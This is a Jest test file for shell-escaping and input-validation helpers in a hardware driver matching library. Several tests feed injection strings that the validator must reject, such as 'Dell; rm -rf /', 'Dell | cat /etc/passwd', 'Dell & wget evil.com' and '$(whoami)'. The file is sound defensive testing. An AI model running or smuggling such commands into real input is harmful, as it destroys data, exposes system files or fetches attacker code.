const { shellEscapeExact, shellEscapeContains, validateMatchValue, SHELL_DANGEROUS, MATCH_VALUE_SAFE } = require('../../src/lib/driver-shell');

describe('shellEscapeExact', () => {
  test('escapes backslash', () => {
    expect(shellEscapeExact('a\\b')).toBe('a\\\\b');
  });

  test('escapes asterisk', () => {
    expect(shellEscapeExact('a*b')).toBe('a\\*b');
  });

  test('escapes question mark', () => {
    expect(shellEscapeExact('a?b')).toBe('a\\?b');
  });

  test('escapes square brackets', () => {
    expect(shellEscapeExact('a[b]c')).toBe('a\\[b\\]c');
  });

  test('leaves regular text unchanged', () => {
    expect(shellEscapeExact('Dell Inc.')).toBe('Dell Inc.');
  });

  test('escapes multiple special chars', () => {
    expect(shellEscapeExact('*?[\\]')).toBe('\\*\\?\\[\\\\\\]');
  });
});

describe('shellEscapeContains', () => {
  test('wraps with asterisks and escapes inner text', () => {
    expect(shellEscapeContains('Dell')).toBe('*Dell*');
  });

  test('escapes special chars in inner text', () => {
    expect(shellEscapeContains('Model [v2]')).toBe('*Model \\[v2\\]*');
  });
});

describe('validateMatchValue', () => {
  test('accepts normal vendor names', () => {
    expect(validateMatchValue('Dell Inc.')).toBeNull();
    expect(validateMatchValue('Hewlett-Packard')).toBeNull();
    expect(validateMatchValue('LENOVO')).toBeNull();
    expect(validateMatchValue('ASUSTeK COMPUTER INC.')).toBeNull();
    expect(validateMatchValue('Micro-Star International Co., Ltd.')).toBeNull();
    expect(validateMatchValue('To Be Filled By O.E.M.')).toBeNull();
  });

  test('accepts normal product names', () => {
    expect(validateMatchValue('Latitude 5520')).toBeNull();
    expect(validateMatchValue('ProBook 450 G8')).toBeNull();
    expect(validateMatchValue('ThinkPad X1 Carbon Gen 9')).toBeNull();
    expect(validateMatchValue('20XW0000GE')).toBeNull();
    expect(validateMatchValue('HP EliteDesk 800 G6 Desktop Mini PC')).toBeNull();
  });

  test('accepts empty/null values', () => {
    expect(validateMatchValue('')).toBeNull();
    expect(validateMatchValue(null)).toBeNull();
    expect(validateMatchValue(undefined)).toBeNull();
  });

  test('accepts only the explicit whole-field wildcard', () => {
    expect(validateMatchValue('*')).toBeNull();
    expect(validateMatchValue('Latitude*')).not.toBeNull();
  });

  test('rejects backtick injection', () => {
    expect(validateMatchValue('Dell`id`')).not.toBeNull();
  });

  test('rejects $() command substitution', () => {
    expect(validateMatchValue('Dell$(whoami)')).not.toBeNull();
  });

  test('rejects single quotes', () => {
    expect(validateMatchValue("Dell'; echo pwned")).not.toBeNull();
  });

  test('rejects double quotes', () => {
    expect(validateMatchValue('Dell" && echo pwned')).not.toBeNull();
  });

  test('rejects semicolons', () => {
    expect(validateMatchValue('Dell; rm -rf /')).not.toBeNull();
  });

  test('rejects pipe', () => {
    expect(validateMatchValue('Dell | cat /etc/passwd')).not.toBeNull();
  });

  test('rejects ampersand', () => {
    expect(validateMatchValue('Dell & wget evil.com')).not.toBeNull();
  });

  test('rejects redirects', () => {
    expect(validateMatchValue('Dell > /tmp/out')).not.toBeNull();
    expect(validateMatchValue('Dell < /etc/passwd')).not.toBeNull();
  });

  test('rejects newlines', () => {
    expect(validateMatchValue('Dell\necho pwned')).not.toBeNull();
    expect(validateMatchValue('Dell\recho pwned')).not.toBeNull();
  });

  test('rejects NUL bytes', () => {
    expect(validateMatchValue('Dell\x00test')).not.toBeNull();
  });

  test('rejects curly braces (shell expansion)', () => {
    expect(validateMatchValue('Dell{a,b}')).not.toBeNull();
  });

  test('accepts parentheses (common in hardware names)', () => {
    expect(validateMatchValue('HP EliteDesk 800 G6 (Desktop Mini PC)')).toBeNull();
    expect(validateMatchValue('ThinkPad X1 Carbon (Gen 9)')).toBeNull();
  });
});

describe('SHELL_DANGEROUS regex', () => {
  test('catches all dangerous chars', () => {
    const dangerous = ['`', '$', "'", '"', ';', '&', '|', '<', '>', '{', '}', '\n', '\r', '\x00'];
    for (const ch of dangerous) {
      expect(SHELL_DANGEROUS.test(`test${ch}test`)).toBe(true);
    }
  });

  test('does not flag safe chars', () => {
    expect(SHELL_DANGEROUS.test('Dell Inc. Latitude-5520 (Gen 3)')).toBe(false);
  });
});
